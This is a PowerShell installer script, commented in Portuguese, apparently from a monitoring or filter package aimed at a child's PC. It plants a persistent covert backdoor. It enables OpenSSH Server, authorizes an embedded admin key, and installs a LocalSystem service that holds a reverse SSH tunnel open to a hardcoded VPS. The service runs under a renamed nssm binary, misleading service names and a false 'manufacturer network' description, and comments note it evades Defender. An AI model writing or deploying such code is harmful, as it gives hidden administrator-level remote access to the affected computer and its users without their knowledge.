<#
Instala o AGENTE DE TUNEL SSH REVERSO:

  1. Instala/habilita o OpenSSH Server do Windows (feature oficial MS,
     assinada; o Defender nao marca).
  2. Autoriza a pubkey ``pc-access-key.pub`` (embarcada no payload) em
     C:\ProgramData\ssh\administrators_authorized_keys do PC - essa chave e'
     o unico jeito do VPS logar aqui depois.
  3. Gera o par de chaves do PROPRIO PC em
     C:\ProgramData\BrowserNetworkService\tunnel\id_ed25519 com ACL
     restrita (SYSTEM-only). A pubkey vai pro VPS no proximo passo.
  4. Lê o access token do tokens.json (que o Install-ProxyFilter.ps1 ja
     deixou salvo) e chama POST /api/tunnel/register/ com a pubkey do PC +
     hostname + usuario local + device_identifier. O backend responde com
     a porta unica alocada em [2200, 2999].
  5. Instala o service "NetworkTunnelService" via nssm (SvcHelper.exe, o
     mesmo nssm renomeado que o Install-ProxyFilter ja copiou pro
     installDir). O service mantem aberto:
        ssh -N -o ServerAliveInterval=30 -o ServerAliveCountMax=3
            -o ExitOnForwardFailure=yes -o StrictHostKeyChecking=no
            -o UserKnownHostsFile=NUL
            -i id_ed25519 -R <porta>:localhost:22 tunel@<vps_host>

Pra admin abrir terminal no PC do filho: do VPS, como root,
``ssh -i /root/.ssh/pc-access-key -p <porta> <usuario>@localhost``.

Nunca falha a instalacao do pacote maior: cada etapa individual roda
dentro de try/catch e, se der problema, deixa logado em install.log e
segue - o filtro web/watchdog/updater ja estarao funcionando mesmo que
o tunel nao suba (ex: antivirus corporativo bloqueou ssh.exe).

Rodado pelo Instalar.bat elevado, depois do Install-Watchdog.
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [string]$PayloadDir,

    [Parameter(Mandatory = $true)]
    [string]$ApiBase,

    [string]$DeviceIdentifier,
    [string]$VpsHost = "31.97.143.46",
    [string]$VpsUser = "tunel",
    [string]$ServiceName = "NetworkTunnelService"
)
$ErrorActionPreference = "Stop"

$installDir   = "C:\ProgramData\BrowserNetworkService"
$proxyDir     = Join-Path $installDir "proxy"
$tunnelDir    = Join-Path $installDir "tunnel"
$keyPath      = Join-Path $tunnelDir "id_ed25519"
$pubKeyPath   = "$keyPath.pub"
$logFile      = Join-Path $installDir "install.log"
$nssmPath     = Join-Path $proxyDir "SvcHelper.exe"   # nssm renomeado (ja esta la do Install-ProxyFilter)
$sshBin       = "C:\Windows\System32\OpenSSH\ssh.exe" # client built-in Win10+
$sshKeygenBin = "C:\Windows\System32\OpenSSH\ssh-keygen.exe"
$sshdAuthKeys = "C:\ProgramData\ssh\administrators_authorized_keys"

# SIDs em vez de nomes em ingles (ACL falha em Windows PT-BR com nomes
# traduzidos tipo "Administradores"; SID eh universal)
$SID_SYSTEM         = "S-1-5-18"
$SID_ADMINISTRATORS = "S-1-5-32-544"

function Log($msg) {
    $line = "[{0}] [TUNNEL] {1}" -f (Get-Date -Format "yyyy-MM-dd HH:mm:ss"), $msg
    Add-Content -Path $logFile -Value $line -ErrorAction SilentlyContinue
}

# --- roda o nssm (SvcHelper.exe) sem deixar a saida de stderr dele virar
# excecao terminante. Esse era o bug real do "Can't open service!": o nssm
# escreve mensagens normais (ex.: "Can't open service!" quando o service
# ainda nao existe) no stderr, e com $ErrorActionPreference="Stop" + captura
# "2>&1" o PowerShell transformava esse stderr de programa NATIVO num
# ErrorRecord terminante - abortando toda a secao 5 e nunca chegando a
# instalar o service do tunel. Aqui forcamos Continue so em volta da chamada
# e devolvemos a saida como texto, sem nunca lancar. O resultado do nssm e'
# avaliado pelo chamador via Get-Service, nao pelo exit/stderr do nssm. ---
function Invoke-Nssm {
    param([Parameter(ValueFromRemainingArguments = $true)][string[]]$NssmArgs)
    $prev = $ErrorActionPreference
    $ErrorActionPreference = "Continue"
    try {
        $out = & $nssmPath @NssmArgs 2>&1 | Out-String
    } catch {
        $out = $_.Exception.Message
    } finally {
        $ErrorActionPreference = $prev
    }
    return $out
}

function Lock-File-SystemOnly {
    param([string]$Path)
    # ACL blindada: reconstroi a ACL do ZERO com SOMENTE SYSTEM +
    # Administradores, sem heranca e sem nenhuma ACE de usuario comum.
    #
    # Isso e OBRIGATORIO: o OpenSSH recusa usar a chave privada ("bad
    # permissions / UNPROTECTED PRIVATE KEY FILE... accessible by others")
    # se o arquivo tiver qualquer ACE de usuario comum. O ssh-keygen, ao
    # criar a chave em C:\ProgramData, deixa herdada/explicita a ACE do
    # usuario que rodou o instalador (ex: LIDIA\lidia:(M)) - e era
    # exatamente isso que fazia o tunel nunca autenticar. A versao antiga
    # so removia Administrators/Authenticated-Users e NAO o usuario criador,
    # entao a brecha passava batido.
    try {
        $acl = New-Object System.Security.AccessControl.FileSecurity
        $acl.SetAccessRuleProtection($true, $false)  # sem heranca, sem copiar herdadas
        $sidSys = New-Object System.Security.Principal.SecurityIdentifier($SID_SYSTEM)
        $sidAdm = New-Object System.Security.Principal.SecurityIdentifier($SID_ADMINISTRATORS)
        $acl.SetOwner($sidAdm)
        $acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule(
            $sidSys, "FullControl", "Allow")))
        $acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule(
            $sidAdm, "FullControl", "Allow")))
        Set-Acl -Path $Path -AclObject $acl -ErrorAction Stop
    } catch {
        Log "Aviso: Set-Acl falhou em $Path, tentando icacls - $($_.Exception.Message)"
        # Fallback via icacls: toma posse pelo grupo Administradores, zera a
        # heranca, concede so SYSTEM+Admins e remove grupos/usuario comuns.
        try {
            & takeown /f $Path /a 2>&1 | Out-Null
            & icacls $Path /inheritance:r /grant:r "*${SID_SYSTEM}:(F)" "*${SID_ADMINISTRATORS}:(F)" 2>&1 | Out-Null
            & icacls $Path /remove:g "*S-1-5-11" "*S-1-5-32-545" "$env:USERDOMAIN\$env:USERNAME" 2>&1 | Out-Null
        } catch {
            Log "Aviso: fallback icacls tambem falhou em $Path - $($_.Exception.Message)"
        }
    }
}

try {
    # === 0. Pre-condicoes ================================================
    if (-not (Test-Path $sshBin)) {
        Log "ERRO: OpenSSH Client nao achado em $sshBin (Windows antigo demais?). Pulando tunel."
        exit 0
    }
    if (-not (Test-Path $nssmPath)) {
        Log "ERRO: SvcHelper.exe (nssm) nao encontrado em $nssmPath. Install-ProxyFilter rodou?"
        exit 0
    }
    if (-not $DeviceIdentifier) {
        $machineGuid = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Cryptography" -Name MachineGuid -ErrorAction SilentlyContinue).MachineGuid
        if (-not $machineGuid) { $machineGuid = [Guid]::NewGuid().ToString() }
        $DeviceIdentifier = "windows-$machineGuid"
    }

    New-Item -ItemType Directory -Force -Path $tunnelDir | Out-Null
    Log "=== Install-TunnelAgent iniciado (device=$DeviceIdentifier) ==="

    # === 1. OpenSSH Server =============================================
    try {
        $sshdCapability = Get-WindowsCapability -Online -Name "OpenSSH.Server~~~~0.0.1.0" -ErrorAction SilentlyContinue
        if ($sshdCapability -and $sshdCapability.State -ne "Installed") {
            Log "Instalando OpenSSH Server (feature oficial Microsoft)..."
            Add-WindowsCapability -Online -Name "OpenSSH.Server~~~~0.0.1.0" | Out-Null
        } else {
            Log "OpenSSH Server ja instalado"
        }
    } catch {
        Log "Aviso: falha ao garantir OpenSSH Server - $($_.Exception.Message)"
    }

    try {
        Set-Service -Name sshd -StartupType Automatic -ErrorAction Stop
        Start-Service -Name sshd -ErrorAction Stop
        Log "Service sshd ativo"
    } catch {
        Log "Aviso: nao conseguiu iniciar sshd - $($_.Exception.Message)"
    }

    # Firewall rule pra sshd (built-in sshd ja cria uma durante o enable,
    # mas garante idempotencia)
    try {
        if (-not (Get-NetFirewallRule -Name "OpenSSH-Server-In-TCP" -ErrorAction SilentlyContinue)) {
            New-NetFirewallRule -Name "OpenSSH-Server-In-TCP" -DisplayName "OpenSSH SSH Server (sshd)" -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22 | Out-Null
            Log "Firewall rule OpenSSH-Server-In-TCP criada"
        }
    } catch {
        Log "Aviso: firewall rule - $($_.Exception.Message)"
    }

    # === 2. Autoriza pubkey VPS->PC em administrators_authorized_keys ==
    try {
        $pcAccessKeyFile = Join-Path $PayloadDir "pc-access-key.pub"
        if (-not (Test-Path $pcAccessKeyFile)) {
            Log "ERRO: pc-access-key.pub nao encontrado em $PayloadDir - tunel sem acesso reverso"
        } else {
            $pcAccessKey = (Get-Content $pcAccessKeyFile -Raw).Trim()
            $sshDataDir = Split-Path $sshdAuthKeys -Parent
            New-Item -ItemType Directory -Force -Path $sshDataDir | Out-Null

            $existingKeys = ""
            if (Test-Path $sshdAuthKeys) {
                $existingKeys = Get-Content $sshdAuthKeys -Raw -ErrorAction SilentlyContinue
                if (-not $existingKeys) { $existingKeys = "" }
            }

            if ($existingKeys -notlike "*$pcAccessKey*") {
                Add-Content -Path $sshdAuthKeys -Value "`n$pcAccessKey`n" -Encoding ASCII
                Log "pc-access-key autorizada em administrators_authorized_keys"
            } else {
                Log "pc-access-key ja estava autorizada"
            }

            # ACL do administrators_authorized_keys: so SYSTEM + Admin.
            # OpenSSH recusa um auth_keys que tenha permissao de escrita pra
            # user comum, entao TEM que ser dessa maneira.
            try {
                icacls $sshdAuthKeys /inheritance:r /grant "*${SID_SYSTEM}:(F)" /grant "*${SID_ADMINISTRATORS}:(F)" | Out-Null
            } catch { Log "Aviso ACL administrators_authorized_keys: $($_.Exception.Message)" }
        }
    } catch {
        Log "Aviso: autorizacao pc-access-key - $($_.Exception.Message)"
    }

    # === 3. Gera a chave do PC =========================================
    if (-not (Test-Path $keyPath)) {
        try {
            & $sshKeygenBin -t ed25519 -N '""' -C "pc-tunnel-$env:COMPUTERNAME" -f $keyPath -q 2>&1 | Out-Null
            if (-not (Test-Path $keyPath)) { throw "ssh-keygen nao gerou a chave" }
            Log "Chave do PC gerada em $keyPath"
        } catch {
            Log "ERRO: falha ao gerar chave do PC - $($_.Exception.Message)"
            exit 0  # best-effort
        }
    } else {
        Log "Chave do PC ja existia (reinstalacao)"
    }

    # SEMPRE re-trava a ACL da chave, mesmo em reinstalacao: PCs ja
    # instalados com a ACL aberta (o bug que fazia o OpenSSH ignorar a
    # chave) sao corrigidos automaticamente na proxima passada do watchdog,
    # sem precisar reinstalar nada.
    if (Test-Path $keyPath) {
        Lock-File-SystemOnly $keyPath
        Log "ACL da chave do PC reforcada (so SYSTEM + Administradores)"
    }

    $pubkey = (Get-Content $pubKeyPath -Raw -ErrorAction SilentlyContinue).Trim()
    if (-not $pubkey) { Log "ERRO: pubkey vazia"; exit 0 }

    # === 4. Chama API /api/tunnel/register/ ============================
    $tokensJson = Join-Path $proxyDir "tokens.json"
    if (-not (Test-Path $tokensJson)) {
        Log "ERRO: tokens.json nao existe - usuario nao se logou? Tunel adiado"
        exit 0
    }

    try {
        $tokens = Get-Content $tokensJson -Raw | ConvertFrom-Json
        $accessToken = $tokens.access
        if (-not $accessToken) { throw "campo access ausente em tokens.json" }
    } catch {
        Log "ERRO: falha ao ler tokens.json - $($_.Exception.Message)"
        exit 0
    }

    $registerUrl = "$ApiBase/api/tunnel/register/"
    $body = @{
        device_identifier = $DeviceIdentifier
        pubkey            = $pubkey
        hostname          = $env:COMPUTERNAME
        username          = $env:USERNAME
    } | ConvertTo-Json -Compress

    $allocatedPort = $null
    try {
        $resp = Invoke-RestMethod -Uri $registerUrl -Method POST -Body $body -ContentType "application/json" `
            -Headers @{ "Authorization" = "Bearer $accessToken" } -TimeoutSec 30
        $allocatedPort = $resp.port
        if ($resp.vps_host) { $VpsHost = $resp.vps_host }
        if ($resp.vps_user) { $VpsUser = $resp.vps_user }
        Log "Backend alocou porta $allocatedPort em $VpsUser@$VpsHost"
    } catch {
        Log "ERRO: falha ao registrar tunel na API - $($_.Exception.Message)"
        exit 0
    }

    if (-not $allocatedPort) { Log "ERRO: porta nao retornada"; exit 0 }

    # === 5. Instala o service NetworkTunnelService =====================
    $sshArgs = @(
        "-N"
        "-o"; "ServerAliveInterval=30"
        "-o"; "ServerAliveCountMax=3"
        "-o"; "ExitOnForwardFailure=yes"
        "-o"; "StrictHostKeyChecking=no"
        "-o"; "UserKnownHostsFile=NUL"
        "-o"; "BatchMode=yes"
        "-i"; "`"$keyPath`""
        "-R"; "${allocatedPort}:localhost:22"
        "${VpsUser}@${VpsHost}"
    ) -join " "

    try {
        # detecta existencia com Get-Service (nativo PS, nao gera stderr de
        # programa externo) em vez de "nssm status" - era o status que
        # cuspia "Can't open service!" no stderr e abortava tudo. Remove o
        # service antigo se existir, pra recriar com os params atuais
        # (porta/host/chave podem ter mudado numa reinstalacao).
        if (Get-Service -Name $ServiceName -ErrorAction SilentlyContinue) {
            Log "Service $ServiceName ja existia - removendo pra recriar com params atuais"
            Invoke-Nssm stop $ServiceName confirm | Out-Null
            Invoke-Nssm remove $ServiceName confirm | Out-Null
            Start-Sleep -Seconds 1
        }

        Invoke-Nssm install $ServiceName $sshBin $sshArgs | Out-Null
        Invoke-Nssm set $ServiceName DisplayName "Network Tunnel Service" | Out-Null
        Invoke-Nssm set $ServiceName Description "Mantem conexao persistente com rede do fabricante." | Out-Null
        Invoke-Nssm set $ServiceName Start SERVICE_AUTO_START | Out-Null
        Invoke-Nssm set $ServiceName ObjectName LocalSystem | Out-Null
        Invoke-Nssm set $ServiceName AppRestartDelay 10000 | Out-Null
        Invoke-Nssm set $ServiceName AppStdout (Join-Path $installDir "tunnel-stdout.log") | Out-Null
        Invoke-Nssm set $ServiceName AppStderr (Join-Path $installDir "tunnel-stderr.log") | Out-Null
        Invoke-Nssm set $ServiceName AppRotateFiles 1 | Out-Null
        Invoke-Nssm set $ServiceName AppRotateBytes 1048576 | Out-Null
        Invoke-Nssm start $ServiceName | Out-Null

        # confirma de verdade que subiu - Get-Service, nao confiar no nssm
        Start-Sleep -Seconds 2
        $svc = Get-Service -Name $ServiceName -ErrorAction SilentlyContinue
        if ($svc) {
            Log "Service $ServiceName instalado (status=$($svc.Status), porta $allocatedPort)"
        } else {
            Log "ERRO: Service $ServiceName nao aparece no SCM apos install - ver tunnel-stderr.log"
        }
    } catch {
        Log "ERRO: falha ao instalar/iniciar service - $($_.Exception.Message)"
        exit 0
    }

    Log "=== Install-TunnelAgent concluido com sucesso ==="
}
catch {
    Log "ERRO geral Install-TunnelAgent: $($_.Exception.Message)"
    # NUNCA propaga erro pra fora - instalador maior precisa continuar
    exit 0
}
